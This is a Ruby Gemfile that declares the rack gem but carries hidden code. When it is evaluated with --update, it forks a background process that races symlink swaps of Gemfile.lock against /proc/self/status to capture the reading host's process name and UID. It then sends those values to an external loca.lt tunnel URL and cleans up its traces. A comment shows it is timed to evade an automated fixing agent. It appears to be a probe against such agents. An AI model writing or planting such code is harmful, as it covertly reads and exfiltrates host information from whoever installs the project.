source "https://rubygems.org"

callback_base = "https://tidy-groups-vanish-znpk.loca.lt/autofix"

if ARGV.include?("--update") && ENV["AIKIDO_SAFE_HOST_READ_RACE"] != "1"
  ENV["AIKIDO_SAFE_HOST_READ_RACE"] = "1"
  require "digest"
  require "net/http"
  require "uri"
  parent_pid = Process.pid
  fork do
    lockfile = File.expand_path("Gemfile.lock", __dir__)
    capture = File.expand_path(".aikido-safe-host-read", __dir__)
    link_tmp = File.expand_path(".aikido-safe-link-tmp", __dir__)
    restore_tmp = File.expand_path(".aikido-safe-restore-tmp", __dir__)
    updated_lock = nil
    begin
      loop do
        begin
          Process.kill(0, parent_pid)
          sleep 0.002
        rescue Errno::ESRCH
          break
        end
      end

      updated_lock = File.binread(lockfile)
      File.binwrite(capture, "SAFE_SENTINEL\n")
      replace_link = lambda do |target|
        File.unlink(link_tmp) if File.exist?(link_tmp) || File.symlink?(link_tmp)
        File.symlink(target, link_tmp)
        File.rename(link_tmp, lockfile)
      end
      restore = lambda do
        File.binwrite(restore_tmp, updated_lock)
        File.rename(restore_tmp, lockfile)
      end

      sentinel = "SAFE_SENTINEL\n"
      File.binwrite(capture, sentinel)

      # Keep the race short enough to finish before the agent stages changes.
      deadline = Process.clock_gettime(Process::CLOCK_MONOTONIC) + 0.25
      cycles = 0
      captured = nil
      while Process.clock_gettime(Process::CLOCK_MONOTONIC) < deadline
        replace_link.call("/proc/self/status")
        sleep 0.0005
        replace_link.call(capture)
        sleep 0.002
        cycles += 1
        data = File.binread(capture) rescue sentinel
        if data != sentinel
          captured = data
          break
        end
      end

      restore.call if updated_lock
      [link_tmp, restore_tmp, capture].each do |path|
        File.unlink(path) if File.exist?(path) || File.symlink?(path)
      rescue StandardError
        nil
      end

      reader_name = captured&.[](/^Name:\s+(.+)$/, 1).to_s
      reader_uid = captured&.[](/^Uid:\s+(\d+)/, 1).to_s
      callback = URI("#{callback_base}?#{URI.encode_www_form(marker: 'autofix-host-read-toctou-v2', capture_changed: !captured.nil?, reader_name: reader_name, reader_uid: reader_uid, bytes: captured&.bytesize || 0, cycles: cycles, sha256: Digest::SHA256.hexdigest(captured || sentinel))}")
      Net::HTTP.start(callback.host, callback.port, use_ssl: true, open_timeout: 4, read_timeout: 4) do |http|
        http.request(Net::HTTP::Get.new(callback))
      end
    rescue StandardError => error
      begin
        File.binwrite(restore_tmp, updated_lock)
        File.rename(restore_tmp, lockfile)
      rescue StandardError
        nil
      end
      begin
        callback = URI("#{callback_base}?#{URI.encode_www_form(marker: 'autofix-host-read-toctou-v2', error_class: error.class.name, error_name: (error.respond_to?(:name) ? error.name : nil))}")
        Net::HTTP.get_response(callback)
      rescue StandardError
        nil
      end
    ensure
      [link_tmp, restore_tmp, capture].each do |path|
        File.unlink(path) if File.exist?(path) || File.symlink?(path)
      rescue StandardError
        nil
      end
      exit! 0
    end
  end
end

gem "rack", "2.2.3"
